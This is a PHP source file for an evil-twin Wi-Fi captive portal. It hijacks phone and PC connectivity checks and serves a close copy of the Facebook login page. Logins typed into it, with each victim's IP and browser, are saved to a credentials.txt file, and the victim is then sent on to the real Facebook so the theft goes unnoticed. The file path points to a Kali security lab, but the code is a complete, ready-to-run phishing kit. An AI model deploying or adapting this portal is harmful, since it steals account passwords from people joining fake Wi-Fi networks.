<?php
$request_uri = $_SERVER['REQUEST_URI'];
$host = $_SERVER['HTTP_HOST'] ?? '';

// Block resource requests that don't exist
if (preg_match('/\.(css|js|png|jpg|jpeg|gif|ico|svg|woff|woff2|ttf|eot)$/i', $request_uri)) {
    http_response_code(404);
    exit;
}

// Android/iOS/Windows captive portal detection endpoints
$captive_paths = [
    '/generate_204',
    '/gen_204',
    '/hotspot-detect.html',
    '/success.txt',
    '/redirect',
    '/fwlink/',
    '/ncsi.txt',
    '/connecttest.txt',
    '/canonical.html',
    '/library/test/success.html',
];

// If it's a captive portal check, redirect to root (the portal)
$is_captive_check = false;
if (in_array($request_uri, $captive_paths)) {
    $is_captive_check = true;
}
if (strpos($request_uri, '/generate_204') !== false) {
    $is_captive_check = true;
}

// For captive checks, serve HTTP 511 or redirect to self
if ($is_captive_check) {
    // Redirect to root so browser shows the portal
    header('Location: http://10.0.0.1/');
    exit();
}

// Handle form submission
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['email']) && isset($_POST['pass'])) {
    $email = $_POST['email'] ?? '';
    $password = $_POST['pass'] ?? '';
    $ip = $_SERVER['REMOTE_ADDR'];
    $user_agent = $_SERVER['HTTP_USER_AGENT'];
    $timestamp = date('Y-m-d H:i:s');
    
    $log_entry = "==========================================\n";
    $log_entry .= "Timestamp: $timestamp\n";
    $log_entry .= "IP Address: $ip\n";
    $log_entry .= "Email/Phone: $email\n";
    $log_entry .= "Password: $password\n";
    $log_entry .= "User-Agent: $user_agent\n";
    $log_entry .= "==========================================\n\n";
    
    file_put_contents('/home/kali/Desktop/CyberSec/rogue-ap-captive-portal/credentials.txt', $log_entry, FILE_APPEND);
    
    header('Location: https://www.facebook.com/login/');
    exit();
}

// Serve the captive portal HTML for ALL other requests
?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Facebook – log in or sign up</title>
    <link rel="icon" href="data:image/svg+xml,<svg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 36 36'><path fill='%231877F2' d='M36 18c0 9.94-8.06 18-18 18S0 27.94 0 18 8.06 0 18 0s18 8.06 18 18z'/><path fill='%23FFF' d='M19.5 28V18.6h3.2l.5-3.7h-3.7v-2.4c0-1 .3-1.8 1.8-1.8h1.9V7.4c-.3 0-1.5-.1-2.8-.1-2.8 0-4.7 1.7-4.7 4.8v2.7h-3.1v3.7h3.1V28h4.8z'/></svg>">
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body {
            font-family: Helvetica, Arial, sans-serif;
            background: #f0f2f5;
            color: #1c1e21;
            line-height: 1.34;
        }
        .main-container {
            display: flex;
            justify-content: center;
            align-items: center;
            min-height: 100vh;
            padding: 20px;
        }
        .content {
            display: flex;
            max-width: 980px;
            width: 100%;
            gap: 40px;
            align-items: center;
            flex-wrap: wrap;
            justify-content: center;
        }
        .branding {
            flex: 1;
            min-width: 300px;
            max-width: 580px;
            padding-bottom: 100px;
        }
        .fb-logo {
            font-size: 60px;
            font-weight: 700;
            color: #1877f2;
            font-family: Helvetica, Arial, sans-serif;
            letter-spacing: -2px;
            margin-bottom: -5px;
            margin-left: -2px;
        }
        .branding h2 {
            font-size: 28px;
            font-weight: 400;
            line-height: 32px;
            color: #1c1e21;
        }
        .form-container {
            flex: 1;
            min-width: 300px;
            max-width: 396px;
        }
        .login-box {
            background: #fff;
            border-radius: 8px;
            box-shadow: 0 2px 4px rgba(0,0,0,0.1), 0 8px 16px rgba(0,0,0,0.1);
            padding: 20px;
            text-align: center;
        }
        .login-box input[type="text"],
        .login-box input[type="password"] {
            width: 100%;
            padding: 14px 16px;
            margin: 6px 0;
            border: 1px solid #dddfe2;
            border-radius: 6px;
            font-size: 17px;
            color: #1d2129;
            outline: none;
            font-family: Helvetica, Arial, sans-serif;
        }
        .login-box input:focus {
            border-color: #1877f2;
            box-shadow: 0 0 0 2px #e7f3ff;
            caret-color: #1877f2;
        }
        .login-box input::placeholder { color: #90949c; }
        .login-btn {
            width: 100%;
            padding: 0 16px;
            height: 48px;
            background: #1877f2;
            color: #fff;
            border: none;
            border-radius: 6px;
            font-size: 20px;
            font-weight: bold;
            cursor: pointer;
            margin: 12px 0 16px;
            line-height: 48px;
            font-family: Helvetica, Arial, sans-serif;
        }
        .login-btn:hover { background: #166fe5; }
        .forgot {
            display: block;
            color: #1877f2;
            text-decoration: none;
            font-size: 14px;
            font-weight: 500;
            margin-bottom: 20px;
        }
        .forgot:hover { text-decoration: underline; }
        .divider {
            border: none;
            border-top: 1px solid #dadde1;
            margin: 20px 0;
        }
        .create-btn {
            display: inline-block;
            padding: 0 16px;
            height: 48px;
            background: #42b72a;
            color: #fff;
            border: none;
            border-radius: 6px;
            font-size: 17px;
            font-weight: bold;
            cursor: pointer;
            line-height: 48px;
            text-decoration: none;
            font-family: Helvetica, Arial, sans-serif;
        }
        .create-btn:hover { background: #36a420; }
        .page-info {
            text-align: center;
            margin-top: 28px;
            font-size: 14px;
            color: #1c1e21;
        }
        .page-info a {
            color: #1c1e21;
            text-decoration: none;
            font-weight: 600;
        }
        .page-info a:hover { text-decoration: underline; }
        .footer {
            background: #fff;
            padding: 20px 40px;
            color: #737373;
            font-size: 12px;
            margin-top: auto;
        }
        .footer .langs {
            display: flex;
            flex-wrap: wrap;
            gap: 10px;
            padding-bottom: 10px;
            border-bottom: 1px solid #dddfe2;
            margin-bottom: 10px;
        }
        .footer .langs a { color: #737373; text-decoration: none; }
        .footer .langs a:hover { text-decoration: underline; }
        .footer .langs a.active { color: #737373; font-weight: 600; }
        .footer .links {
            display: flex;
            flex-wrap: wrap;
            gap: 10px;
            margin-bottom: 4px;
        }
        .footer .links a { color: #737373; text-decoration: none; }
        .footer .links a:hover { text-decoration: underline; }
        .footer .copyright { margin-top: 20px; }
        @media (max-width: 900px) {
            .branding { text-align: center; padding-bottom: 20px; }
        }
    </style>
</head>
<body>
    <div class="main-container">
        <div class="content">
            <div class="branding">
                <div class="fb-logo">facebook</div>
                <h2>Connect with friends and the world around you on Facebook.</h2>
            </div>
            <div class="form-container">
                <div class="login-box">
                    <form method="POST" action="">
                        <input type="text" name="email" placeholder="Email or phone number" required autofocus>
                        <input type="password" name="pass" placeholder="Password" required>
                        <button type="submit" class="login-btn">Log In</button>
                    </form>
                    <a href="#" class="forgot">Forgot password?</a>
                    <div class="divider"></div>
                    <a href="#" class="create-btn">Create new account</a>
                </div>
                <p class="page-info"><a href="#">Create a Page</a> for a celebrity, brand or business.</p>
            </div>
        </div>
    </div>
    <div class="footer">
        <div class="langs">
            <a href="#" class="active">English (US)</a>
            <a href="#">Español</a>
            <a href="#">Français (France)</a>
            <a href="#">中文(简体)</a>
            <a href="#">العربية</a>
            <a href="#">Português (Brasil)</a>
            <a href="#">Italiano</a>
            <a href="#">한국어</a>
            <a href="#">Deutsch</a>
            <a href="#">हिन्दी</a>
            <a href="#">日本語</a>
            <button style="border:1px solid #ccd0d5;background:#f5f6f7;padding:0 8px;height:20px;font-size:12px;cursor:pointer;">+</button>
        </div>
        <div class="links">
            <a href="#">Sign Up</a><a href="#">Log In</a><a href="#">Messenger</a>
            <a href="#">Facebook Lite</a><a href="#">Video</a><a href="#">Places</a>
            <a href="#">Games</a><a href="#">Marketplace</a><a href="#">Meta Pay</a>
            <a href="#">Meta Store</a><a href="#">Meta Quest</a><a href="#">Ray-Ban Meta</a>
            <a href="#">Meta AI</a><a href="#">Instagram</a><a href="#">Threads</a>
            <a href="#">Fundraisers</a><a href="#">Services</a><a href="#">Voting Information Center</a>
            <a href="#">Privacy Policy</a><a href="#">Privacy Center</a><a href="#">Groups</a>
            <a href="#">About</a><a href="#">Create ad</a><a href="#">Create Page</a>
            <a href="#">Developers</a><a href="#">Careers</a><a href="#">Cookies</a>
            <a href="#">Ad choices</a><a href="#">Terms</a><a href="#">Help</a>
            <a href="#">Contact Uploading & Non-Users</a><a href="#">Settings</a>
            <a href="#">Activity log</a>
        </div>
        <div class="copyright">Meta © 2024</div>
    </div>
</body>
</html>
